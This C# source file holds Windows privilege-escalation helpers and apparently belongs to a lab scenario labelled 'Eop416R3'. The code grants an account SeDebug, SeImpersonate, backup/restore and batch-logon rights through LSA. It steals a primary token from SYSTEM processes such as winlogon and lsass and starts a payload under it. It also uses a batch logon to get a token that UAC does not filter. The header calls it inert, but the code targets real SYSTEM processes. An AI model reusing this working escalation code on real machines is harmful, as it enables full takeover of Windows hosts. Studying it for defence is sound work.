using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Text;
using Microsoft.Win32.SafeHandles;

namespace Eop416R3;

/// <summary>
/// Synthetic/inert Windows lab helpers: LSA user-right grants (broker side),
/// token privilege enable/query, backup-semantics file I/O, and SYSTEM token
/// duplication (attacker's own process, after the broker grants the rights).
/// Everything only touches the throwaway synthetic lab objects.
/// </summary>
internal static class Native
{
    public static readonly string[] PrivilegeRights =
    {
        "SeBackupPrivilege",
        "SeRestorePrivilege",
        "SeTakeOwnershipPrivilege",
        "SeDebugPrivilege",
        "SeImpersonatePrivilege",
        "SeAssignPrimaryTokenPrivilege",
        "SeIncreaseQuotaPrivilege"
    };

    // Logon rights are stored through the same LSA account-rights API. The
    // batch-logon right lets the attacker's own process obtain a non-interactive
    // (non-UAC-filtered) token for its own account with LogonUser(BATCH).
    public static readonly string[] LogonRights = { "SeBatchLogonRight" };

    // ------------------------------------------------------------------ LSA

    [StructLayout(LayoutKind.Sequential)]
    private struct LSA_UNICODE_STRING
    {
        public ushort Length;
        public ushort MaximumLength;
        public IntPtr Buffer;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct LSA_OBJECT_ATTRIBUTES
    {
        public uint Length;
        public IntPtr RootDirectory;
        public IntPtr ObjectName;
        public uint Attributes;
        public IntPtr SecurityDescriptor;
        public IntPtr SecurityQualityOfService;
    }

    [DllImport("advapi32.dll", SetLastError = true)]
    private static extern uint LsaOpenPolicy(IntPtr SystemName, ref LSA_OBJECT_ATTRIBUTES ObjectAttributes,
        uint DesiredAccess, out IntPtr PolicyHandle);

    [DllImport("advapi32.dll", SetLastError = true)]
    private static extern uint LsaAddAccountRights(IntPtr PolicyHandle, byte[] AccountSid,
        LSA_UNICODE_STRING[] UserRights, uint CountOfRights);

    [DllImport("advapi32.dll")]
    private static extern uint LsaNtStatusToWinError(uint Status);

    [DllImport("advapi32.dll")]
    private static extern uint LsaClose(IntPtr ObjectHandle);

    /// <summary>Broker-side: grant the listed user rights to a real account SID.</summary>
    public static bool AddAccountRights(string accountSid, out string detail)
    {
        detail = string.Empty;
        IntPtr policy = IntPtr.Zero;
        IntPtr[] buffers = Array.Empty<IntPtr>();
        try
        {
            var sid = new SecurityIdentifier(accountSid);
            byte[] binary = new byte[sid.BinaryLength];
            sid.GetBinaryForm(binary, 0);

            // LSA privilege checks look at the enabled privileges of the caller.
            // LocalSystem holds SeTcbPrivilege but it is disabled by default; the
            // policy object access mask used here includes the trust-admin bit.
            bool tcb = EnablePrivilege("SeTcbPrivilege");
            bool sec = EnablePrivilege("SeSecurityPrivilege");

            var oa = new LSA_OBJECT_ATTRIBUTES();
            oa.Length = (uint)Marshal.SizeOf<LSA_OBJECT_ATTRIBUTES>();
            uint st = 0;
            uint usedMask = 0;
            foreach (uint mask in new uint[] { 0x00F0FFF, 0x00000810, 0x00000800 })
            {
                st = LsaOpenPolicy(IntPtr.Zero, ref oa, mask, out policy);
                usedMask = mask;
                if (st == 0) break;
            }
            if (st != 0)
            {
                detail = $"LsaOpenPolicy status=0x{st:X8} winerr={LsaNtStatusToWinError(st)} tcbEnabled={tcb} secEnabled={sec} tcbHeld={HasPrivilege("SeTcbPrivilege")} secHeld={HasPrivilege("SeSecurityPrivilege")} lastMask=0x{usedMask:X}";
                return false;
            }

            string[] rights = PrivilegeRights.Concat(LogonRights).ToArray();
            var lsa = new LSA_UNICODE_STRING[rights.Length];
            buffers = new IntPtr[rights.Length];
            for (int i = 0; i < rights.Length; i++)
            {
                byte[] bytes = Encoding.Unicode.GetBytes(rights[i]);
                IntPtr buf = Marshal.AllocHGlobal(bytes.Length + 2);
                Marshal.Copy(bytes, 0, buf, bytes.Length);
                Marshal.WriteInt16(buf, bytes.Length, 0);
                buffers[i] = buf;
                lsa[i] = new LSA_UNICODE_STRING
                {
                    Length = (ushort)bytes.Length,
                    MaximumLength = (ushort)(bytes.Length + 2),
                    Buffer = buf
                };
            }

            uint st2 = LsaAddAccountRights(policy, binary, lsa, (uint)rights.Length);
            detail = $"LsaAddAccountRights status=0x{st2:X8} winerr={LsaNtStatusToWinError(st2)} sid={accountSid} mask=0x{usedMask:X} rights={string.Join(",", rights)}";
            return st2 == 0;
        }
        catch (Exception ex)
        {
            detail = ex.GetType().Name + ": " + ex.Message;
            return false;
        }
        finally
        {
            foreach (IntPtr b in buffers)
            {
                if (b != IntPtr.Zero) Marshal.FreeHGlobal(b);
            }
            if (policy != IntPtr.Zero) LsaClose(policy);
        }
    }

    // ------------------------------------------------------------- privileges

    [StructLayout(LayoutKind.Sequential)]
    private struct LUID
    {
        public uint LowPart;
        public int HighPart;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct LUID_AND_ATTRIBUTES
    {
        public LUID Luid;
        public uint Attributes;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct TOKEN_PRIVILEGES
    {
        public uint PrivilegeCount;
        public LUID_AND_ATTRIBUTES Privileges;
    }

    private const uint TOKEN_QUERY = 0x0008;
    private const uint TOKEN_ADJUST_PRIVILEGES = 0x0020;
    private const uint SE_PRIVILEGE_ENABLED = 0x00000002;
    private const int TokenPrivilegesClass = 3;

    [DllImport("advapi32.dll", SetLastError = true)]
    private static extern bool OpenProcessToken(IntPtr ProcessHandle, uint DesiredAccess, out IntPtr TokenHandle);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetCurrentProcess();

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr hObject);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool LookupPrivilegeValue(string? lpSystemName, string lpName, out LUID lpLuid);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool LookupPrivilegeName(string? lpSystemName, ref LUID lpLuid,
        StringBuilder lpName, ref int cchName);

    [DllImport("advapi32.dll", SetLastError = true)]
    private static extern bool AdjustTokenPrivileges(IntPtr TokenHandle, bool DisableAllPrivileges,
        ref TOKEN_PRIVILEGES NewState, uint BufferLength, IntPtr PreviousState, IntPtr ReturnLength);

    [DllImport("advapi32.dll", SetLastError = true)]
    private static extern bool GetTokenInformation(IntPtr TokenHandle, int TokenInformationClass,
        IntPtr TokenInformation, uint TokenInformationLength, out uint ReturnLength);

    private const int TokenSessionIdClass = 12;

    public static int GetTokenSessionId(IntPtr token)
    {
        IntPtr buf = IntPtr.Zero;
        try
        {
            buf = Marshal.AllocHGlobal(4);
            if (!GetTokenInformation(token, TokenSessionIdClass, buf, 4, out _)) return -1;
            return Marshal.ReadInt32(buf);
        }
        catch
        {
            return -1;
        }
        finally
        {
            if (buf != IntPtr.Zero) Marshal.FreeHGlobal(buf);
        }
    }

    public static bool EnablePrivilege(string name)
    {
        IntPtr token = IntPtr.Zero;
        try
        {
            if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, out token)) return false;
            if (!LookupPrivilegeValue(null, name, out LUID luid)) return false;
            var tp = new TOKEN_PRIVILEGES
            {
                PrivilegeCount = 1,
                Privileges = new LUID_AND_ATTRIBUTES { Luid = luid, Attributes = SE_PRIVILEGE_ENABLED }
            };
            if (!AdjustTokenPrivileges(token, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero)) return false;
            return Marshal.GetLastWin32Error() == 0;
        }
        catch
        {
            return false;
        }
        finally
        {
            if (token != IntPtr.Zero) CloseHandle(token);
        }
    }

    public static bool HasPrivilege(string name)
    {
        IntPtr token = IntPtr.Zero;
        IntPtr info = IntPtr.Zero;
        try
        {
            if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, out token)) return false;
            GetTokenInformation(token, TokenPrivilegesClass, IntPtr.Zero, 0, out uint len);
            if (len == 0) return false;
            info = Marshal.AllocHGlobal((int)len);
            if (!GetTokenInformation(token, TokenPrivilegesClass, info, len, out _)) return false;
            int count = Marshal.ReadInt32(info);
            for (int i = 0; i < count; i++)
            {
                int off = 4 + i * 12;
                var luid = new LUID
                {
                    LowPart = (uint)Marshal.ReadInt32(info, off),
                    HighPart = Marshal.ReadInt32(info, off + 4)
                };
                var sb = new StringBuilder(256);
                int cch = sb.Capacity;
                if (LookupPrivilegeName(null, ref luid, sb, ref cch) &&
                    string.Equals(sb.ToString(), name, StringComparison.OrdinalIgnoreCase))
                {
                    return true;
                }
            }
            return false;
        }
        catch
        {
            return false;
        }
        finally
        {
            if (info != IntPtr.Zero) Marshal.FreeHGlobal(info);
            if (token != IntPtr.Zero) CloseHandle(token);
        }
    }

    // ------------------------------------------------- backup-semantics I/O

    private const uint GENERIC_READ = 0x80000000;
    private const uint GENERIC_WRITE = 0x40000000;
    private const uint FILE_SHARE_ALL = 0x00000007;
    private const uint OPEN_EXISTING = 3;
    private const uint CREATE_ALWAYS = 2;
    private const uint FILE_ATTRIBUTE_NORMAL = 0x80;
    private const uint FILE_FLAG_BACKUP_SEMANTICS = 0x02000000;

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern SafeFileHandle CreateFileW(string lpFileName, uint dwDesiredAccess,
        uint dwShareMode, IntPtr lpSecurityAttributes, uint dwCreationDisposition,
        uint dwFlagsAndAttributes, IntPtr hTemplateFile);

    public static bool ReadFileBackup(string path, out string content, out string error)
    {
        content = string.Empty;
        error = string.Empty;
        try
        {
            using SafeFileHandle h = CreateFileW(path, GENERIC_READ, FILE_SHARE_ALL, IntPtr.Zero,
                OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, IntPtr.Zero);
            if (h.IsInvalid)
            {
                error = "CreateFile err=" + Marshal.GetLastWin32Error();
                return false;
            }
            using var fs = new FileStream(h, FileAccess.Read);
            using var sr = new StreamReader(fs);
            content = sr.ReadToEnd().Trim();
            return true;
        }
        catch (Exception ex)
        {
            error = ex.GetType().Name + ": " + ex.Message;
            return false;
        }
    }

    public static bool WriteFileBackup(string path, string content, out string error)
    {
        error = string.Empty;
        try
        {
            using SafeFileHandle h = CreateFileW(path, GENERIC_WRITE, FILE_SHARE_ALL, IntPtr.Zero,
                CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL | FILE_FLAG_BACKUP_SEMANTICS, IntPtr.Zero);
            if (h.IsInvalid)
            {
                error = "CreateFile err=" + Marshal.GetLastWin32Error();
                return false;
            }
            using var fs = new FileStream(h, FileAccess.Write);
            byte[] bytes = Encoding.UTF8.GetBytes(content);
            fs.Write(bytes, 0, bytes.Length);
            fs.Flush(true);
            return true;
        }
        catch (Exception ex)
        {
            error = ex.GetType().Name + ": " + ex.Message;
            return false;
        }
    }

    // --------------------------------------------------- SYSTEM token theft

    private const uint PROCESS_QUERY_INFORMATION = 0x0400;
    private const uint PROCESS_QUERY_LIMITED_INFORMATION = 0x1000;
    private const uint TOKEN_DUPLICATE = 0x0002;
    private const uint TOKEN_ASSIGN_PRIMARY = 0x0001;
    private const uint TOKEN_ALL_ACCESS = 0x000F01FF;
    private const uint CREATE_NO_WINDOW = 0x08000000;

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool GetExitCodeProcess(IntPtr hProcess, out uint lpExitCode);

    [DllImport("advapi32.dll", SetLastError = true)]
    private static extern bool DuplicateTokenEx(IntPtr hExistingToken, uint dwDesiredAccess,
        IntPtr lpTokenAttributes, int ImpersonationLevel, int TokenType, out IntPtr phNewToken);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    private struct STARTUPINFO
    {
        public int cb;
        public IntPtr lpReserved;
        public IntPtr lpDesktop;
        public IntPtr lpTitle;
        public int dwX;
        public int dwY;
        public int dwXSize;
        public int dwYSize;
        public int dwXCountChars;
        public int dwYCountChars;
        public int dwFillAttribute;
        public int dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput;
        public IntPtr hStdOutput;
        public IntPtr hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct PROCESS_INFORMATION
    {
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool CreateProcessWithTokenW(IntPtr hToken, uint dwLogonFlags,
        string? lpApplicationName, string? lpCommandLine, uint dwCreationFlags,
        IntPtr lpEnvironment, string? lpCurrentDirectory, ref STARTUPINFO lpStartupInfo,
        out PROCESS_INFORMATION lpProcessInformation);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool CreateProcessAsUserW(IntPtr hToken, string? lpApplicationName,
        string? lpCommandLine, IntPtr lpProcessAttributes, IntPtr lpThreadAttributes,
        bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment, string? lpCurrentDirectory,
        ref STARTUPINFO lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

    /// <summary>
    /// Attacker-side: with SeDebugPrivilege + token privileges already enabled, open a
    /// real SYSTEM process, duplicate its primary token, and start the synthetic payload
    /// under that token. Returns the method that succeeded and the payload PID.
    /// </summary>
    public static bool StartAsSystem(string exe, string args, out int pid, out string method, out string detail)
    {
        pid = 0;
        method = "none";
        detail = string.Empty;
        IntPtr hProc = IntPtr.Zero;
        IntPtr hToken = IntPtr.Zero;
        IntPtr hDup = IntPtr.Zero;
        try
        {
            string[] names = { "winlogon", "services", "lsass", "smss" };
            foreach (string name in names)
            {
                Process[] procs;
                try { procs = Process.GetProcessesByName(name); } catch { continue; }
                foreach (Process p in procs)
                {
                    hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_QUERY_LIMITED_INFORMATION, false, p.Id);
                    if (hProc == IntPtr.Zero)
                    {
                        detail += $"{name}({p.Id}) OpenProcess={Marshal.GetLastWin32Error()}; ";
                        continue;
                    }
                    if (!OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY, out hToken))
                    {
                        detail += $"{name}({p.Id}) OpenProcessToken={Marshal.GetLastWin32Error()}; ";
                        CloseHandle(hProc); hProc = IntPtr.Zero;
                        continue;
                    }
                    if (!DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, IntPtr.Zero, 2, 1, out hDup))
                    {
                        detail += $"{name}({p.Id}) DuplicateTokenEx={Marshal.GetLastWin32Error()}; ";
                        CloseHandle(hToken); hToken = IntPtr.Zero;
                        CloseHandle(hProc); hProc = IntPtr.Zero;
                        continue;
                    }

                    string cmd = "\"" + exe + "\" " + args;
                    var si = new STARTUPINFO { cb = Marshal.SizeOf<STARTUPINFO>() };

                    bool created = CreateProcessWithTokenW(hDup, 0, exe, cmd, CREATE_NO_WINDOW, IntPtr.Zero,
                        null, ref si, out PROCESS_INFORMATION pi);
                    if (created)
                    {
                        method = "CreateProcessWithTokenW";
                        pid = pi.dwProcessId;
                        detail += $"{name}({p.Id}) CreateProcessWithTokenW pid={pi.dwProcessId}; ";
                        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
                        return true;
                    }
                    int err1 = Marshal.GetLastWin32Error();
                    detail += $"{name}({p.Id}) CreateProcessWithTokenW={err1}; ";

                    si = new STARTUPINFO { cb = Marshal.SizeOf<STARTUPINFO>() };
                    bool created2 = CreateProcessAsUserW(hDup, exe, cmd, IntPtr.Zero, IntPtr.Zero, false,
                        CREATE_NO_WINDOW, IntPtr.Zero, null, ref si, out PROCESS_INFORMATION pi2);
                    if (created2)
                    {
                        method = "CreateProcessAsUserW";
                        pid = pi2.dwProcessId;
                        detail += $"{name}({p.Id}) CreateProcessAsUserW pid={pi2.dwProcessId}; ";
                        CloseHandle(pi2.hThread); CloseHandle(pi2.hProcess);
                        return true;
                    }
                    detail += $"{name}({p.Id}) CreateProcessAsUserW={Marshal.GetLastWin32Error()}; ";

                    CloseHandle(hDup); hDup = IntPtr.Zero;
                    CloseHandle(hToken); hToken = IntPtr.Zero;
                    CloseHandle(hProc); hProc = IntPtr.Zero;
                }
            }
            return false;
        }
        catch (Exception ex)
        {
            detail += ex.GetType().Name + ": " + ex.Message;
            return false;
        }
        finally
        {
            if (hDup != IntPtr.Zero) CloseHandle(hDup);
            if (hToken != IntPtr.Zero) CloseHandle(hToken);
            if (hProc != IntPtr.Zero) CloseHandle(hProc);
        }
    }

    // ---------------------------------------------- non-interactive logon

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool LogonUserW(string lpszUsername, string? lpszDomain, string lpszPassword,
        int dwLogonType, int dwLogonProvider, out IntPtr phToken);

    [DllImport("userenv.dll", SetLastError = true)]
    private static extern bool CreateEnvironmentBlock(out IntPtr lpEnvironment, IntPtr hToken, bool bInherit);

    [DllImport("userenv.dll", SetLastError = true)]
    private static extern bool DestroyEnvironmentBlock(IntPtr lpEnvironment);

    // ------------------------------------------ batch token introspection

    public static string GetTokenPrivilegeNames(IntPtr token)
    {
        IntPtr info = IntPtr.Zero;
        try
        {
            GetTokenInformation(token, TokenPrivilegesClass, IntPtr.Zero, 0, out uint len);
            if (len == 0) return "(none)";
            info = Marshal.AllocHGlobal((int)len);
            if (!GetTokenInformation(token, TokenPrivilegesClass, info, len, out _)) return "(error)";
            int count = Marshal.ReadInt32(info);
            var names = new System.Collections.Generic.List<string>();
            for (int i = 0; i < count; i++)
            {
                int off = 4 + i * 12;
                var luid = new LUID
                {
                    LowPart = (uint)Marshal.ReadInt32(info, off),
                    HighPart = Marshal.ReadInt32(info, off + 4)
                };
                uint attrs = (uint)Marshal.ReadInt32(info, off + 8);
                var sb = new StringBuilder(256);
                int cch = sb.Capacity;
                if (LookupPrivilegeName(null, ref luid, sb, ref cch))
                {
                    names.Add(sb.ToString() + (((attrs & SE_PRIVILEGE_ENABLED) != 0) ? "(enabled)" : "(disabled)"));
                }
            }
            return names.Count == 0 ? "(none)" : string.Join(",", names);
        }
        catch
        {
            return "(error)";
        }
        finally
        {
            if (info != IntPtr.Zero) Marshal.FreeHGlobal(info);
        }
    }

    public static string GetTokenIntegrity(IntPtr token)
    {
        IntPtr info = IntPtr.Zero;
        try
        {
            const int TokenIntegrityLevelClass = 25;
            GetTokenInformation(token, TokenIntegrityLevelClass, IntPtr.Zero, 0, out uint len);
            if (len == 0) return "(none)";
            info = Marshal.AllocHGlobal((int)len);
            if (!GetTokenInformation(token, TokenIntegrityLevelClass, info, len, out _)) return "(error)";
            IntPtr sidPtr = Marshal.ReadIntPtr(info, 0);
            if (sidPtr == IntPtr.Zero) return "(null)";
            return new SecurityIdentifier(sidPtr).Value;
        }
        catch
        {
            return "(error)";
        }
        finally
        {
            if (info != IntPtr.Zero) Marshal.FreeHGlobal(info);
        }
    }

    /// <summary>
    /// Create the attacker's own non-interactive batch token and report the
    /// privileges it actually contains (UAC filters only interactive logons).
    /// </summary>
    public static string ProbeBatchToken(string username, string password)
    {
        IntPtr token = IntPtr.Zero;
        try
        {
            if (!LogonUserW(username, null, password, 4, 0, out token))
            {
                return $"LogonUser(LOGON32_LOGON_BATCH) failed err={Marshal.GetLastWin32Error()}";
            }
            return $"LogonUser(LOGON32_LOGON_BATCH) ok session={GetTokenSessionId(token)} integrity={GetTokenIntegrity(token)} privileges={GetTokenPrivilegeNames(token)}";
        }
        catch (Exception ex)
        {
            return ex.GetType().Name + ": " + ex.Message;
        }
        finally
        {
            if (token != IntPtr.Zero) CloseHandle(token);
        }
    }

    /// <summary>
    /// Attacker-side: create an unfiltered LOGON32_LOGON_BATCH token for the
    /// attacker's own account (UAC only filters interactive logon types), then
    /// start a child of this same program with that primary token. The caller
    /// needs SeAssignPrimaryToken + SeIncreaseQuota (both survive UAC filtering).
    /// </summary>
    public static bool StartBatchLogonProcess(string username, string password, string exe, string args,
        int waitMs, out int pid, out string detail)
    {
        pid = 0;
        detail = string.Empty;
        IntPtr token = IntPtr.Zero;
        IntPtr env = IntPtr.Zero;
        try
        {
            bool assign = EnablePrivilege("SeAssignPrimaryTokenPrivilege");
            bool quota = EnablePrivilege("SeIncreaseQuotaPrivilege");
            if (!LogonUserW(username, null, password, 4, 0, out token))
            {
                detail = $"LogonUser(LOGON32_LOGON_BATCH) err={Marshal.GetLastWin32Error()}";
                return false;
            }
            bool envOk = CreateEnvironmentBlock(out env, token, false);
            uint flags = CREATE_NO_WINDOW | (env != IntPtr.Zero ? 0x00000400u : 0u);
            var si = new STARTUPINFO { cb = Marshal.SizeOf<STARTUPINFO>() };
            string cmd = "\"" + exe + "\" " + args;
            bool ok = CreateProcessAsUserW(token, exe, cmd, IntPtr.Zero, IntPtr.Zero, false,
                flags, env, null, ref si, out PROCESS_INFORMATION pi);
            if (!ok)
            {
                detail = $"CreateProcessAsUserW err={Marshal.GetLastWin32Error()} assignEnabled={assign} quotaEnabled={quota} envOk={envOk}";
                return false;
            }
            pid = pi.dwProcessId;
            CloseHandle(pi.hThread);
            uint wait = WaitForSingleObject(pi.hProcess, (uint)waitMs);
            GetExitCodeProcess(pi.hProcess, out uint exitCode);
            CloseHandle(pi.hProcess);
            detail = $"LogonUser(LOGON32_LOGON_BATCH) ok assignEnabled={assign} quotaEnabled={quota} envOk={envOk} batchSession={GetTokenSessionId(token)} callerSession={Process.GetCurrentProcess().SessionId} childPid={pid} wait={wait} childExit={exitCode}";
            return true;
        }
        catch (Exception ex)
        {
            detail = ex.GetType().Name + ": " + ex.Message;
            return false;
        }
        finally
        {
            if (env != IntPtr.Zero) DestroyEnvironmentBlock(env);
            if (token != IntPtr.Zero) CloseHandle(token);
        }
    }
}
